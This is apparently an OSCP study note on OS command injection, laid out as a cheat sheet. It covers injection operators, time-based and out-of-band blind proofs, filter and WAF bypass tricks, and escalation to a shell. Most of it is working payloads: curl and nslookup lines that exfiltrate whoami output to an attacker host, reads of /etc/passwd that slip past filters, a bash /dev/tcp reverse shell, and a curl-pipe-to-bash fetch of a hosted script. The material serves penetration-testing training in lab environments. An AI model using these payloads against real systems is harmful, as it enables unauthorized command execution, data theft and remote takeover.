---
title: OS command injection
description: Turn user input that reaches a shell into command execution and a shell
tags:
  - oscp
  - techniques
  - web
  - command-injection
  - rce
  - initial-access
---

# OS command injection

## When to use it

A parameter feeds a feature that shells out: a ping/traceroute tool, DNS lookup, file conversion, PDF/image processing, backup or export, a "run report" button, or any field whose value ends up in a system call. Suspect it whenever the response reflects system-style output or the feature wraps a known CLI tool.

## Method

1. Find the sink. Map every input ([[OSCP/03-Initial-Access/Web/02-Web-Discovery-and-Access-Control|web discovery]]) and note which features likely call out to the OS.
2. Prove execution with the smallest observable test before chaining operators or going blind.
3. If output is not reflected, prove it blind with a time delay or an out-of-band callback you control.
4. Identify the OS, shell, and any filtering from how payloads succeed or fail.
5. Convert to a shell. Match payload to OS/shell and confirm the callback separately from the injection.
6. Preserve the exact request, the operator that worked, and the resulting identity.

## Injection operators

```text
;id            # run after (bash)
| id           # pipe output
|| id          # run if first command fails
&& id          # run if first command succeeds
& id           # background / run both (Windows and bash)
`id`           # command substitution (bash)
$(id)          # command substitution (bash)
%0a id         # newline-separated (URL-encoded)
127.0.0.1;id   # tack onto a legitimate value
```

Windows `cmd.exe`: `&`, `&&`, `|`, `||`. PowerShell: `;` and `|`.

## Proving execution

```bash
# Reflected: inject a marker you can see
127.0.0.1; echo CMDi-7f3a
127.0.0.1 && whoami

# Blind (no output) — time-based
127.0.0.1; sleep 7            # Linux: response hangs ~7s
127.0.0.1 & ping -n 7 127.0.0.1   # Windows: 7 pings ≈ 6s delay

# Blind — out-of-band (most reliable). Run a listener/DNS catcher first.
127.0.0.1; curl http://<LHOST>/$(whoami)        # exfil via HTTP log
127.0.0.1; nslookup $(whoami).<LHOST>           # exfil via DNS
127.0.0.1; ping -c1 <LHOST>                     # bare ICMP callback
```

Catch out-of-band proof with `python3 -m http.server 80`, `sudo tcpdump -i tun0 icmp`, or `sudo responder -I tun0`.

## Filter and WAF bypass

```bash
w'h'o'am'i / w"h"o"am"i    # quote breaks keyword matching
who$@ami / who\ami          # shell no-ops inside a word
{cat,/etc/passwd}           # brace expansion = no spaces
cat</etc/passwd             # redirection instead of space
IFS=,;cat$IFS/etc/passwd    # $IFS instead of space
# base64 the whole command when metachars are filtered
echo aWQK | base64 -d | bash
```

If spaces are blocked use `${IFS}`, `<`, or `{cmd,arg}`. If slashes are blocked, use `${PATH:0:1}` for `/`.

## To a shell

Pick a one-liner from the [[OSCP/Reference/Shells|shells reference]] and inject it as the command. Start the listener first, then fire once.

```bash
# Linux, URL-encode before sending through the parameter
127.0.0.1; bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'
# If bash /dev/tcp is unavailable, host a script and pull it
127.0.0.1; curl http://<LHOST>/sh.sh|bash
```

| Signal                                                                | Likely path                                          |
|-----------------------------------------------------------------------|------------------------------------------------------|
| Output of your marker appears in the response                         | Reflected injection — read files, then shell         |
| Feature wraps a named CLI tool (ping, nslookup, convert, wkhtmltopdf) | Known argument-injection or shell-metachar sink      |
| No output but consistent time delay                                   | Blind time-based — confirm with OOB before shelling  |
| Metacharacters stripped but callback still fires on encoded payload   | Filter is incomplete — escalate with encoding/`$IFS` |

## HTB examples

- [[Writeups/HTB-Machines/MonitorsFour-Writeup|MonitorsFour]]: authenticated Cacti input reached `rrdtool`, giving command execution used to drop a webshell and pull a reverse shell.
- [[Writeups/HTB-Machines/CCTV-Writeup|CCTV]]: default credentials preceded a ZoneMinder command-injection entry point.
- [[Writeups/HTB-Machines/UnderPass|UnderPass]]: a versioned service (daloRADIUS/Apache) reached execution — read the source before firing.

## Stop conditions

Do not spray reverse-shell payloads before you can state: the endpoint, the parameter, the operator that executed a marker, and the OS/shell. If the callback fails, separate **request reached the app**, **command executed**, and **callback reached the listener** before changing the payload.

Next: stabilize with the [[OSCP/Reference/Shells|shells reference]] and move to [[OSCP/04-Linux-Escalation/04-Linux-Privilege-Escalation|Linux]] or [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation|Windows]] escalation.
